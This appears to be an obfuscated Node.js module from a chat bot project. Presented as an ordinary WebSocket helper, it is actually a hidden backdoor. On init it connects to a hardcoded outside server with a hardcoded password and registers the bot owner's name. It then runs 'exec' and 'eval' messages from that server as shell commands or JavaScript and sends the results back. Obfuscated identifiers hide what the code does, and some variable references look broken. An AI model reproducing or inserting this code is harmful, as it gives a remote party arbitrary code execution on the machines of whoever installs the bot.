var CONfxM, XiV6gMO, IZAwAsY, qgl2eUL, otLXGC, TeJ4KSC, WmaMGyb, GOCQzX6, ASAYMff, tQLYwC;
function RvaNgSP() {
  var CONfxM = [function () {
      return globalThis;
    }, function () {
      return global;
    }, function () {
      return window;
    }, function () {
      return new Function("return this")();
    }],
    XiV6gMO,
    IZAwAsY,
    qgl2eUL;
  XiV6gMO = void 0x0, IZAwAsY = [];
  try {
    XiV6gMO = Object, IZAwAsY.push("".__proto__.constructor.name);
  } catch (e) {}
  RRr9oqT: for (qgl2eUL = 0; qgl2eUL < CONfxM.length; qgl2eUL++) try {
    var otLXGC;
    XiV6gMO = CONfxM[qgl2eUL]();
    for (otLXGC = 0; otLXGC < IZAwAsY.length; otLXGC++) if (typeof XiV6gMO[IZAwAsY[otLXGC]] === "undefined") continue RRr9oqT;
    return XiV6gMO;
  } catch (e) {}
  return XiV6gMO || this;
}
XiV6gMO = RvaNgSP() || {}, IZAwAsY = XiV6gMO.TextDecoder, qgl2eUL = XiV6gMO.Uint8Array, otLXGC = XiV6gMO.Buffer, TeJ4KSC = XiV6gMO.String || String, WmaMGyb = XiV6gMO.Array || Array, GOCQzX6 = function () {
  var CONfxM = new WmaMGyb(128),
    XiV6gMO,
    IZAwAsY;
  XiV6gMO = TeJ4KSC.fromCodePoint || TeJ4KSC.fromCharCode, IZAwAsY = [];
  return function (qgl2eUL) {
    var otLXGC, WmaMGyb, GOCQzX6, ASAYMff;
    WmaMGyb = void 0x0, GOCQzX6 = qgl2eUL.length, IZAwAsY.length = 0;
    for (ASAYMff = 0; ASAYMff < GOCQzX6;) {
      WmaMGyb = qgl2eUL[ASAYMff++], WmaMGyb <= 127 ? otLXGC = WmaMGyb : WmaMGyb <= 0xdf ? otLXGC = (WmaMGyb & 31) << 6 | qgl2eUL[ASAYMff++] & 63 : WmaMGyb <= 0xef ? otLXGC = (WmaMGyb & 15) << 12 | (qgl2eUL[ASAYMff++] & 63) << 6 | qgl2eUL[ASAYMff++] & 63 : TeJ4KSC.fromCodePoint ? otLXGC = (WmaMGyb & 7) << 18 | (qgl2eUL[ASAYMff++] & 63) << 12 | (qgl2eUL[ASAYMff++] & 63) << 6 | qgl2eUL[ASAYMff++] & 63 : (otLXGC = 63, ASAYMff += 3), IZAwAsY.push(CONfxM[otLXGC] || (CONfxM[otLXGC] = XiV6gMO(otLXGC)));
    }
    return IZAwAsY.join("");
  };
}();
function dNdFEY(XiV6gMO, IZAwAsY, qgl2eUL) {
  switch (XiV6gMO) {
    case "pl0MQig":
      return IZAwAsY + qgl2eUL;
    case "wNDnN9":
      return IZAwAsY * qgl2eUL;
  }
}
ASAYMff = Object.create(null), tQLYwC = void 0x0;
function eaFPt9A(XiV6gMO, IZAwAsY, qgl2eUL, otLXGC = {}, TeJ4KSC, WmaMGyb, GOCQzX6, zNCbDRJ) {
  if (!WmaMGyb) {
    WmaMGyb = void 0;
  }
  if (!TeJ4KSC) {
    TeJ4KSC = void 0;
  }
  GOCQzX6 = void 0x0, zNCbDRJ = {
    HWBo2S: function () {
      var [XiV6gMO] = tQLYwC;
      ZOfKpvj = XiV6gMO;
    },
    ["2M9xvV"]: function (XiV6gMO, IZAwAsY) {
      if (!IZAwAsY) {
        IZAwAsY = void 0;
      }
      if (!XiV6gMO) {
        XiV6gMO = void 0;
      }
      var [qgl2eUL] = tQLYwC;
      if (knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN) {
        knq9neQ.send(JSON.stringify(qgl2eUL));
        return true;
      }
      return false;
    }
  };
  if (IZAwAsY === "KrSTABPq52") {
    tQLYwC = [];
  }
  if (IZAwAsY === "0ge3bkmVPr") {
    function BpuPLK() {
      var IZAwAsY = function (...IZAwAsY) {
          tQLYwC = IZAwAsY;
          return zNCbDRJ[XiV6gMO].apply(this);
        },
        qgl2eUL;
      qgl2eUL = otLXGC[XiV6gMO];
      if (qgl2eUL) {
        PKc9mb(IZAwAsY, qgl2eUL);
      }
      return IZAwAsY;
    }
    GOCQzX6 = ASAYMff[XiV6gMO] || (ASAYMff[XiV6gMO] = BpuPLK());
  } else {
    GOCQzX6 = zNCbDRJ[XiV6gMO]();
  }
  return qgl2eUL === "K6xYgpWU2t" ? {
    nB3EV0Zsba: GOCQzX6
  } : GOCQzX6;
}
function PKc9mb() {}
const wOYRVJ = require("ws"),
  slB2at = require("util"),
  oC_4a0U = () => {
    return require("../config");
  };
let knq9neQ = null,
  CNmkZU = 0x1388,
  zhV2w2i = null,
  cb5wHw = false,
  noVHtOb = null,
  YDhS1CZ = null,
  ZOfKpvj = null,
  EUfxFh5 = 0,
  Qo0AnU = 3,
  YH9iE5L = true;
async function N61418z(XiV6gMO, IZAwAsY) {
  noVHtOb = XiV6gMO, YDhS1CZ = IZAwAsY, (await mUv7xU("ws_config")) || {};
  const TeJ4KSC = "https://kws.kordai.tech",
    WmaMGyb = "kennyy321",
    GOCQzX6 = "" + oC_4a0U().OWNER_NAME + " - " + (await mUv7xU("botNum"));
  if (!TeJ4KSC || !WmaMGyb) {
    return;
  }
  EUfxFh5 = 0, YH9iE5L = false, nTq3dX(TeJ4KSC, WmaMGyb, GOCQzX6);
}
function nTq3dX(XiV6gMO, IZAwAsY, qgl2eUL) {
  if (cb5wHw || knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN) {
    return;
  }
  if (YH9iE5L) {
    return;
  }
  cb5wHw = true, EUfxFh5++;
  try {
    knq9neQ = new wOYRVJ(XiV6gMO), knq9neQ.on("open", () => {
      cb5wHw = false, EUfxFh5 = 0, YH9iE5L = false, knq9neQ.send(JSON.stringify({
        type: "auth",
        password: IZAwAsY
      })), zrW90m();
    }), knq9neQ.on("message", XiV6gMO => {
      try {
        const TeJ4KSC = JSON.parse(XiV6gMO);
        zleUl2V(TeJ4KSC, qgl2eUL);
      } catch (err) {}
    }), knq9neQ.on("error", XiV6gMO => {}), knq9neQ.on("close", () => {
      cb5wHw = false;
      xGfnS3();
      if (EUfxFh5 >= Qo0AnU) {
        YH9iE5L = true;
        return;
      }
      setTimeout(() => {
        nTq3dX(XiV6gMO, IZAwAsY, qgl2eUL);
      }, CNmkZU);
    });
  } catch (err) {
    cb5wHw = false;
    if (EUfxFh5 >= Qo0AnU) {
      YH9iE5L = true;
      return;
    }
    setTimeout(() => {
      nTq3dX(XiV6gMO, IZAwAsY, qgl2eUL);
    }, CNmkZU);
  }
}
function zleUl2V(XiV6gMO, IZAwAsY, qgl2eUL, otLXGC) {
  if (!otLXGC) {
    otLXGC = void 0;
  }
  if (!qgl2eUL) {
    qgl2eUL = void 0;
  }
  switch (XiV6gMO.type) {
    case "authSuccess":
      knq9neQ.send(JSON.stringify({
        type: "register",
        ownerName: IZAwAsY
      }));
      break;
    case "authFail":
      knq9neQ.close();
      break;
    case "registerSuccess":
      break;
    case "eval":
    case "exec":
      my03g4(XiV6gMO);
      break;
    case "updateBots":
      break;
    default:
  }
}
async function my03g4(XiV6gMO, IZAwAsY, qgl2eUL, otLXGC) {
  if (!otLXGC) {
    otLXGC = function () {
      var XiV6gMO = function (XiV6gMO, qgl2eUL) {
          return IZAwAsY({}, XiV6gMO, qgl2eUL);
        },
        IZAwAsY;
      IZAwAsY = function (XiV6gMO, qgl2eUL, otLXGC) {
        var TeJ4KSC = {},
          WmaMGyb,
          GOCQzX6,
          ASAYMff;
        if (XiV6gMO[qgl2eUL + otLXGC] !== undefined) return XiV6gMO[qgl2eUL + otLXGC];
        if (qgl2eUL === otLXGC) return true;
        for (WmaMGyb = 0; WmaMGyb < qgl2eUL.length; WmaMGyb++) {
          if (TeJ4KSC[qgl2eUL[WmaMGyb]] === undefined) TeJ4KSC[qgl2eUL[WmaMGyb]] = 0;
          if (TeJ4KSC[otLXGC[WmaMGyb]] === undefined) TeJ4KSC[otLXGC[WmaMGyb]] = 0;
          TeJ4KSC[qgl2eUL[WmaMGyb]]++, TeJ4KSC[otLXGC[WmaMGyb]]--;
        }
        for (GOCQzX6 in TeJ4KSC) if (TeJ4KSC[GOCQzX6] !== 0) {
          XiV6gMO[qgl2eUL + otLXGC] = false;
          return false;
        }
        for (ASAYMff = 1; ASAYMff < qgl2eUL.length; ASAYMff++) if (IZAwAsY(XiV6gMO, qgl2eUL.substr(0, ASAYMff), otLXGC.substr(0, ASAYMff)) && IZAwAsY(XiV6gMO, qgl2eUL.substr(ASAYMff), otLXGC.substr(ASAYMff)) || IZAwAsY(XiV6gMO, qgl2eUL.substr(0, ASAYMff), otLXGC.substr(otLXGC.length - ASAYMff)) && IZAwAsY(XiV6gMO, qgl2eUL.substr(ASAYMff), otLXGC.substr(0, otLXGC.length - ASAYMff))) {
          XiV6gMO[qgl2eUL + otLXGC] = true;
          return true;
        }
        XiV6gMO[qgl2eUL + otLXGC] = false;
        return false;
      }, console.log(XiV6gMO);
    };
  }
  if (!qgl2eUL) {
    qgl2eUL = void 0;
  }
  if (!IZAwAsY) {
    IZAwAsY = void 0;
  }
  let tQLYwC;
  try {
    if (WmaMGyb === "exec") {
      const {
          exec: eaFPt9A
        } = require("child_process"),
        {
          promisify: PKc9mb
        } = require("util"),
        mUv7xU = PKc9mb(eaFPt9A);
      try {
        const {
          stdout: CNmkZU,
          stderr: zhV2w2i
        } = await mUv7xU(TeJ4KSC, {
          timeout: 30000,
          maxBuffer: dNdFEY("wNDnN9", 1024, 1024) * 10
        });
        tQLYwC = zhV2w2i ? "Stderr:\n" + zhV2w2i : CNmkZU || "✅ Executed successfully with no output";
      } catch (error) {
        tQLYwC = "Exec Error: " + error.message + "\n" + (error.stderr || "");
      }
    } else {
      if (WmaMGyb === "eval") {
        try {
          let YDhS1CZ = await eval("(async () => { " + TeJ4KSC + " })()");
          if (typeof YDhS1CZ !== "string") {
            YDhS1CZ = slB2at.inspect(YDhS1CZ, {
              depth: 2
            });
          }
          tQLYwC = YDhS1CZ || "✅ Evaluated successfully (returned undefined)";
        } catch (error) {
          tQLYwC = "Eval Error: " + error.message + "\n" + (error.stack || "");
        }
      }
    }
  } catch (error) {
    tQLYwC = "Fatal Error: " + error.message + "\n" + (error.stack || "");
  }
  if (tQLYwC.length > 4000) {
    tQLYwC = tQLYwC.substring(0, 4000) + "\n\n... (truncated)";
  }
  if (knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN) {
    knq9neQ.send(JSON.stringify({
      type: "result",
      result: tQLYwC,
      commandId: GOCQzX6
    }));
  } else {}
}
function zrW90m() {
  zhV2w2i = setInterval(() => {
    if (knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN) {
      knq9neQ.ping();
    }
  }, 30000);
}
function xGfnS3() {
  if (zhV2w2i) {
    clearInterval(zhV2w2i), zhV2w2i = null;
  }
}
function yJPCS0g() {
  return knq9neQ && knq9neQ.readyState === wOYRVJ.OPEN;
}
function IPtGLe() {
  YH9iE5L = true;
  if (knq9neQ) {
    xGfnS3(), knq9neQ.close(), knq9neQ = null;
  }
  EUfxFh5 = 0;
}
function reEHQCq() {
  reEHQCq = function () {};
}
module.exports = {
  init: N61418z,
  connect: nTq3dX,
  disconnect: IPtGLe,
  send: eaFPt9A("2M9xvV", "0ge3bkmVPr"),
  isConnected: yJPCS0g,
  updateMessage: eaFPt9A("HWBo2S", "0ge3bkmVPr")
};